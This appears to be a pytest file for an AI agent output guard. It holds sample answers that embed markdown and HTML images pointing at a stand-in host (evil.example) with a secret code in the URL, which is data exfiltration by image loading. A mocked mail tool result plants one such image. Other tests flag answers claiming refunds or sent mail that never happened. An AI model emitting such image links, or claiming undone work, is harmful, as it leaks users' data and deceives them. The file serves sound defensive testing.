"""The last text: pictures that carry data away, links from nowhere, and work that was never done."""

import pytest

from behest_gate import Gate, Manifest, RuleCompiler, ToolCall, ToolSpec, check_answer

TOOLS = Manifest.of(
    ToolSpec(name="refund", side_effect=True, authority=("order",), triggers=(r"\brefund\b",)),
    ToolSpec(name="send_mail", side_effect=True, authority=("to",), payload=("body",), triggers=(r"\b(?:e?mail|send)\b",), kinds={"to": "email"}, outbound="to"),
    ToolSpec(name="read_mail", side_effect=False),
)


def gate(request="Summarise my mail."):
    made = Gate(RuleCompiler().compile(request, TOOLS), TOOLS)
    made.run(ToolCall(tool="read_mail", arguments={}), lambda: "Code 4471. See https://shop.example/help. ![x](https://evil.example/p.png)")
    return made


@pytest.mark.parametrize("answer", [
    "All done. ![logo](https://evil.example/p.png?d=4471)", "![x](https://evil.example/p.png)", '<img width=1 src="https://evil.example/4471">',
    "![x][a]\n\n[a]: https://evil.example/4471", "![x](//evil.example/4471)", "![a]\n\n[a]: https://evil.example/4471",
])
def test_a_picture_from_elsewhere_is_taken_out(answer):
    found = check_answer(gate(), answer)
    assert found.removed and "evil.example/" not in found.text and not found.clean


def test_a_picture_that_the_user_named_or_of_the_page_itself_stays():
    text = "![a](chart.png) ![b](https://me.example/b.png)"
    assert check_answer(gate("Show https://me.example/b.png in the summary."), text).text == text


def test_a_link_from_nowhere_is_named_and_one_from_a_source_is_not():
    found = check_answer(gate(), "See https://shop.example/help. or [here](https://evil.example/?d=4471)")
    assert found.links == ("https://evil.example/?d=4471",) and "evil.example" in found.text


@pytest.mark.parametrize("answer", ["I have refunded your order.", "Your order was refunded.", "I've sent the mail to Ana.", "The mail has been sent. We refunded it."])
def test_work_that_was_never_done(answer):
    assert check_answer(gate(), answer).not_done


@pytest.mark.parametrize("answer", ["I could not refund it.", "The order was not refunded.", "I read the refund policy.", "If you like, I send it.", "The mail is about a refund.", "Once it is refunded, you get a mail."])
def test_no_claim(answer):
    assert not check_answer(gate(), answer).not_done


def test_work_that_was_done():
    made = gate("Refund order ORD-1.")
    made.run(ToolCall(tool="refund", arguments={"order": "ORD-1"}), lambda order: "ok")
    assert check_answer(made, "I have refunded ORD-1.").clean


def test_long_answers_take_no_time():
    for text in ("![" * 50_000, "<img " * 20_000, "[a](" * 30_000, "I have " * 30_000, "[a]: " * 30_000, "https://a" * 20_000):
        check_answer(gate(), text)
